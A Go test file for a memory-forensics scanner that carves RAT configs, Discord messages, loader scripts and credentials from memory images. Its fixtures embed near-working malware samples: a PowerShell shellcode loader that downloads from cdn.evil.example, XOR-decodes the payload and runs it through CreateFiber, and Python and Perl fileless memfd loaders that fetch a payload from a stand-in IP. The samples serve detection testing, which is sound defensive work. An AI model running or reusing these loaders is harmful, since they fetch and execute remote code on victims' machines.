package memscan

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

// encodeDotNetUS builds a realistic .NET #US (User String) heap blob with
// compressed-length-prefixed UTF-16LE strings and 0x00 terminal bytes.
func encodeDotNetUS(items ...string) []byte {
	var out []byte
	out = append(out, 0x00) // #US stream always begins with empty string byte 0x00
	for _, s := range items {
		wide := toUTF16LE([]byte(s))
		byteLen := len(wide) + 1 // UTF-16LE bytes + terminal byte
		if byteLen < 0x80 {
			out = append(out, byte(byteLen))
		} else {
			out = append(out, byte(0x80|(byteLen>>8)), byte(byteLen&0xff))
		}
		out = append(out, wide...)
		out = append(out, 0x00)
	}
	return out
}

func TestDecodeDiscordSnowflake(t *testing.T) {
	ts, ok := DecodeDiscordSnowflake("1443941781149585468")
	if !ok {
		t.Fatal("expected valid Discord snowflake")
	}
	if got := ts.UTC().Format(time.RFC3339); got != "2025-11-28T12:29:07Z" {
		t.Fatalf("snowflake timestamp = %s, want 2025-11-28T12:29:07Z", got)
	}

	// Reject malformed / non-snowflake strings.
	for _, bad := range []string{"", "12345", "144394178114958546a", "999999999999999999999", "000000000000000001"} {
		if _, ok := DecodeDiscordSnowflake(bad); ok {
			t.Errorf("expected snowflake %q to be rejected", bad)
		}
	}
}

func TestCarveRATConfigs_AsyncRATDotNetUSAndFamilies(t *testing.T) {
	blob := make([]byte, 32*1024)

	// 1. Realistic AsyncRAT #US heap (odd/even alignment shifts) + ASCII metadata nearby.
	copy(blob[2048:], "Client.Settings\x00AsyncClient\x00GetHostAddresses\x00")
	us := encodeDotNetUS(
		"Client.Settings",
		"0.5.7B",
		"Pastebin",
		"https://pastebin.com/raw/AbCdEf12",
		"Key",
		"TXlBc3luY1JBVEtleTEyMzQ1Njc4OTAxMjM0NTY3ODk=",
		"MTX",
		"AsyncMutex_6SI8OkPEx",
		"BDOS",
		"HWID",
		"Stub",
		"Default",
		"198.51.100.77",
		"6606",
	)
	copy(blob[2200:], us)

	// 2. QuasarRAT managed heap config block far away.
	qUS := encodeDotNetUS(
		"Quasar.Client",
		"Client.Settings",
		"Version",
		"1.4.1.0",
		"Hosts",
		"c2.quasar-test.example",
		"Ports",
		"4782",
		"Mutex",
		"QSR_MUTEX_M611Sw92",
		"EncryptionKey",
		"UXVhc2FyS2V5MTIzNDU2Nzg=",
	)
	copy(blob[16384:], qUS)

	// 3. Benign .NET text with a single weak token should NOT trigger.
	copy(blob[28000:], toUTF16LE([]byte("GetHostAddresses helper documentation only")))

	cfgs := CarveRATConfigs(blob, 0)
	if len(cfgs) != 2 {
		t.Fatalf("got %d RAT configs, want 2: %+v", len(cfgs), cfgs)
	}

	var asyncCfg, quasarCfg *RATConfig
	for i := range cfgs {
		switch cfgs[i].Family {
		case "AsyncRAT":
			asyncCfg = &cfgs[i]
		case "QuasarRAT":
			quasarCfg = &cfgs[i]
		}
	}
	if asyncCfg == nil {
		t.Fatalf("missing AsyncRAT config in %+v", cfgs)
	}
	if asyncCfg.Version != "0.5.7B" {
		t.Errorf("AsyncRAT Version = %q, want 0.5.7B", asyncCfg.Version)
	}
	if asyncCfg.PastebinURL != "https://pastebin.com/raw/AbCdEf12" {
		t.Errorf("AsyncRAT PastebinURL = %q", asyncCfg.PastebinURL)
	}
	if asyncCfg.Key != "TXlBc3luY1JBVEtleTEyMzQ1Njc4OTAxMjM0NTY3ODk=" {
		t.Errorf("AsyncRAT Key = %q", asyncCfg.Key)
	}
	if asyncCfg.Mutex != "AsyncMutex_6SI8OkPEx" {
		t.Errorf("AsyncRAT Mutex = %q", asyncCfg.Mutex)
	}
	if asyncCfg.C2Host != "198.51.100.77" || asyncCfg.C2Port != "6606" {
		t.Errorf("AsyncRAT C2 = %s:%s, want 198.51.100.77:6606", asyncCfg.C2Host, asyncCfg.C2Port)
	}
	if asyncCfg.Group != "Default" {
		t.Errorf("AsyncRAT Group = %q, want Default", asyncCfg.Group)
	}

	if quasarCfg == nil {
		t.Fatalf("missing QuasarRAT config in %+v", cfgs)
	}
	if quasarCfg.C2Host != "c2.quasar-test.example" || quasarCfg.C2Port != "4782" || quasarCfg.Mutex != "QSR_MUTEX_M611Sw92" {
		t.Errorf("unexpected QuasarRAT fields: %+v", quasarCfg)
	}
}

func TestCarveDiscordMessages(t *testing.T) {
	blob := make([]byte, 16*1024)

	// Full Discord DM JSON fragment with nested author object and real snowflake ID.
	dm := `{"id":"1443941781149585468","type":0,"content":"drop the loader at https://cdn.example/stage2.ps1","channel_id":"1443940000000000001","author":{"id":"112233445566778899","username":"operator42","global_name":"Operator 42"}}`
	copy(blob[1024:], dm)

	// Non-Discord JSON with "content" but no Discord snowflake/author should NOT match.
	benign := `{"id":"42","content":"plain web article body","author":{"name":"alice"}}`
	copy(blob[4096:], benign)

	msgs := CarveDiscordMessages(blob, 0)
	if len(msgs) != 1 {
		t.Fatalf("got %d Discord messages, want 1: %+v", len(msgs), msgs)
	}
	m := msgs[0]
	if m.MessageID != "1443941781149585468" {
		t.Errorf("MessageID = %q, want 1443941781149585468", m.MessageID)
	}
	if got := m.TimestampUTC.UTC().Format(time.RFC3339); got != "2025-11-28T12:29:07Z" {
		t.Errorf("TimestampUTC = %s, want 2025-11-28T12:29:07Z", got)
	}
	if m.Author != "operator42" || m.AuthorID != "112233445566778899" {
		t.Errorf("Author=%q AuthorID=%q", m.Author, m.AuthorID)
	}
	if m.ChannelID != "1443940000000000001" {
		t.Errorf("ChannelID = %q", m.ChannelID)
	}
	if !strings.Contains(m.ContentPreview, "stage2.ps1") {
		t.Errorf("ContentPreview = %q", m.ContentPreview)
	}
	if m.Offset != 1024 {
		t.Errorf("Offset = %d, want 1024", m.Offset)
	}
}

func TestCarveScripts_XORLoaderAndNoPEImportFP(t *testing.T) {
	blob := make([]byte, 32*1024)

	script := strings.Join([]string{
		"# Stage2 Fiber Loader",
		"$wc = New-Object System.Net.WebClient",
		"$raw = $wc.DownloadString('https://cdn.evil.example/shellcode.b64')",
		"$buf = [Convert]::FromBase64String($raw)",
		"for ($i = 0; $i -lt $buf.Length; $i++) { $buf[$i] = $buf[$i] -bxor 0x5A }",
		"$addr = [Kernel32]::VirtualAlloc(0, $buf.Length, 0x3000, 0x40)",
		"$fiber = [Kernel32]::CreateFiber(0, $addr, 0)",
		"[Kernel32]::SwitchToFiber($fiber)",
	}, "\n")
	copy(blob[2048:], script)

	// Bare PE import table names separated by NULs must NOT false-positive.
	copy(blob[16384:], "kernel32.dll\x00VirtualAlloc\x00CreateFiber\x00SwitchToFiber\x00LoadLibraryA\x00")

	scripts := CarveScripts(blob, 0)
	if len(scripts) != 1 {
		t.Fatalf("got %d carved scripts, want 1: %+v", len(scripts), scripts)
	}
	sc := scripts[0]
	if sc.Language != "powershell" {
		t.Errorf("Language = %q, want powershell", sc.Language)
	}
	if sc.XORKey != "0x5a" {
		t.Errorf("XORKey = %q, want 0x5a", sc.XORKey)
	}
	if len(sc.URLs) != 1 || sc.URLs[0] != "https://cdn.evil.example/shellcode.b64" {
		t.Errorf("URLs = %v", sc.URLs)
	}
	wantSum := sha256.Sum256([]byte(script))
	if sc.SHA256 != hex.EncodeToString(wantSum[:]) {
		t.Errorf("SHA256 = %s, want %s", sc.SHA256, hex.EncodeToString(wantSum[:]))
	}
	if sc.Offset != 2048 {
		t.Errorf("Offset = %d, want 2048", sc.Offset)
	}
	indSet := strings.Join(sc.Indicators, ",")
	for _, want := range []string{"bxor", "download_string", "virtual_alloc", "create_fiber", "switch_to_fiber"} {
		if !strings.Contains(indSet, want) {
			t.Errorf("missing indicator %q in %v", want, sc.Indicators)
		}
	}
}

func TestCarveScripts_LinuxMemfdFilelessLoaderAndNoSymbolFP(t *testing.T) {
	blob := make([]byte, 48*1024)

	// 1. Positive: Python in-memory memfd_create + /proc/self/fd/ fileless loader.
	pyLoader := strings.Join([]string{
		"import ctypes, os, urllib.request",
		"data = urllib.request.urlopen('http://198.51.100.55/stage.elf').read()",
		"fd = os.memfd_create('kworker', 0)",
		"os.write(fd, data)",
		"os.execve(f'/proc/self/fd/{fd}', ['[kworker/0:1]'], os.environ)",
	}, "\n")
	copy(blob[2048:], pyLoader)

	// 2. Positive: Perl syscall(319) + /proc/self/fd/ fileless loader.
	perlLoader := strings.Join([]string{
		"#!/usr/bin/perl",
		"$fd = syscall(319, '', 1);",
		"open($fh, '>&=' . $fd);",
		"print $fh $payload;",
		"exec {'/proc/self/fd/' . $fd} '[kworker/u2:0]';",
	}, "\n")
	copy(blob[16384:], perlLoader)

	// 3. Negative: bare glibc symbol table entries must NOT false-positive.
	copy(blob[28672:], "libc.so.6\x00memfd_create\x00__GI_memfd_create\x00fexecve\x00")
	// 4. Negative: plain text mentioning memfd_create without script/loader context.
	copy(blob[32768:], "glibc manual page for memfd_create anonymous memory file descriptor")
	// 5. Negative: ordinary log message referencing /proc/self/fd/ without loader context.
	copy(blob[36864:], "warning: unable to inspect /proc/self/fd/3 permission denied")

	scripts := CarveScripts(blob, 0)
	if len(scripts) != 2 {
		t.Fatalf("got %d carved scripts, want 2: %+v", len(scripts), scripts)
	}

	var sawPy, sawPerl bool
	for _, sc := range scripts {
		indSet := strings.Join(sc.Indicators, ",")
		switch sc.Language {
		case "python":
			if strings.Contains(indSet, "memfd_create") &&
				strings.Contains(indSet, "proc_self_fd") &&
				len(sc.URLs) == 1 && sc.URLs[0] == "http://198.51.100.55/stage.elf" {
				sawPy = true
			}
		case "perl":
			if strings.Contains(indSet, "syscall_319") &&
				strings.Contains(indSet, "proc_self_fd") {
				sawPerl = true
			}
		}
	}
	if !sawPy || !sawPerl {
		t.Fatalf("expected Python and Perl Linux fileless loaders, got py=%v perl=%v (%+v)", sawPy, sawPerl, scripts)
	}
}

func TestCarveCredentials_DockerAndStealer(t *testing.T) {
	blob := make([]byte, 16*1024)

	dockerBlock := "Docker Hub:\nURL: https://login.docker.com/u/login\nUsername: devops_jdoe\nPassword: Sup3rSecretDocker!\n"
	copy(blob[1024:], dockerBlock)
	// Duplicate entry elsewhere should be deduplicated.
	copy(blob[3072:], dockerBlock)

	stealerBlock := "URL: https://vpn.corp.example/login\nUsername: admin_ops\nPassword: CorpVpnPass#2026\n"
	copy(blob[6144:], stealerBlock)

	// Placeholder / non-credential noise must NOT match.
	copy(blob[10240:], "Username: %s\nPassword: <password>\n")
	copy(blob[12000:], "Password: ********\n")

	creds := CarveCredentials(blob, 0)
	if len(creds) != 2 {
		t.Fatalf("got %d credentials, want 2: %+v", len(creds), creds)
	}
	var sawDocker, sawVPN bool
	for _, c := range creds {
		if c.Service == "Docker Hub" && c.Username == "devops_jdoe" && c.Password == "Sup3rSecretDocker!" {
			sawDocker = true
		}
		if c.Service == "vpn.corp.example" && c.Username == "admin_ops" && c.Password == "CorpVpnPass#2026" {
			sawVPN = true
		}
	}
	if !sawDocker || !sawVPN {
		t.Fatalf("missing expected credentials: docker=%v vpn=%v (%+v)", sawDocker, sawVPN, creds)
	}
}

func TestScanImage_DeepCarveEndToEndStreaming(t *testing.T) {
	// Multi-chunk streaming scan with small chunk size + overlap to verify boundary handling.
	blob := make([]byte, 128*1024)

	copy(blob[1000:], "Client.Settings\x00")
	copy(blob[1040:], encodeDotNetUS(
		"0.5.8",
		"Pastebin",
		"https://pastebin.com/raw/StreamingTest1",
		"MTX",
		"AsyncMutex_Stream99",
		"BDOS",
		"HWID",
	))

	// Place Discord message near a 32 KiB chunk boundary.
	dm := `{"id":"1443941781149585468","content":"exfil complete","author":{"id":"112233445566778899","username":"ghost"}}`
	copy(blob[32760:], dm)

	// Place XOR PowerShell script in chunk 2.
	ps := "# loader\n$d = (New-Object Net.WebClient).DownloadFile('http://198.51.100.9/a.bin','C:\\Temp\\a.bin'); $x = $b -bxor 0x42"
	copy(blob[65000:], ps)

	// Place Docker Hub credential in chunk 3.
	cred := "Docker Hub:\nUsername: ci_runner\nPassword: TokenValue9988!\n"
	copy(blob[96000:], cred)

	sc := New(Options{ChunkSize: 32 * 1024, Overlap: 8 * 1024})
	var evs []model.Event
	rep, err := sc.ScanImage(context.Background(), bytes.NewReader(blob), int64(len(blob)), []Span{{Off: 0, Len: int64(len(blob))}}, func(e model.Event) error {
		evs = append(evs, e)
		return nil
	})
	if err != nil {
		t.Fatalf("ScanImage failed: %v", err)
	}

	var sawRAT, sawDiscord, sawScript, sawCred bool
	for _, e := range evs {
		switch e.EventType {
		case EventRATConfig:
			if e.Extra["rat_family"] == "AsyncRAT" && e.Extra["pastebin_url"] == "https://pastebin.com/raw/StreamingTest1" {
				sawRAT = true
			}
		case EventDiscordMessage:
			if e.Extra["discord_message_id"] == "1443941781149585468" &&
				e.Timestamp.UTC().Format(time.RFC3339) == "2025-11-28T12:29:07Z" &&
				e.User == "ghost" {
				sawDiscord = true
			}
		case EventCarvedScript:
			if e.Extra["xor_key"] == "0x42" && strings.Contains(e.Extra["urls"], "http://198.51.100.9/a.bin") {
				sawScript = true
			}
		case EventCarvedCredential:
			if e.Extra["credential_service"] == "Docker Hub" && e.Extra["credential_username"] == "ci_runner" {
				sawCred = true
			}
		}
	}
	if !sawRAT || !sawDiscord || !sawScript || !sawCred {
		t.Fatalf("missing deep-carved events: rat=%v discord=%v script=%v cred=%v (counts=%v)",
			sawRAT, sawDiscord, sawScript, sawCred, rep.Counts)
	}

	// Verify DisableDeepCarve suppresses all deep-carving events.
	scOff := New(Options{ChunkSize: 32 * 1024, Overlap: 8 * 1024, DisableDeepCarve: true})
	repOff, err := scOff.ScanImage(context.Background(), bytes.NewReader(blob), int64(len(blob)), []Span{{Off: 0, Len: int64(len(blob))}}, func(model.Event) error {
		return nil
	})
	if err != nil {
		t.Fatalf("ScanImage (DisableDeepCarve) failed: %v", err)
	}
	for _, et := range []string{EventRATConfig, EventDiscordMessage, EventCarvedScript, EventCarvedCredential} {
		if repOff.Counts[et] != 0 {
			t.Errorf("expected 0 %s events when DisableDeepCarve=true, got %d", et, repOff.Counts[et])
		}
	}
}
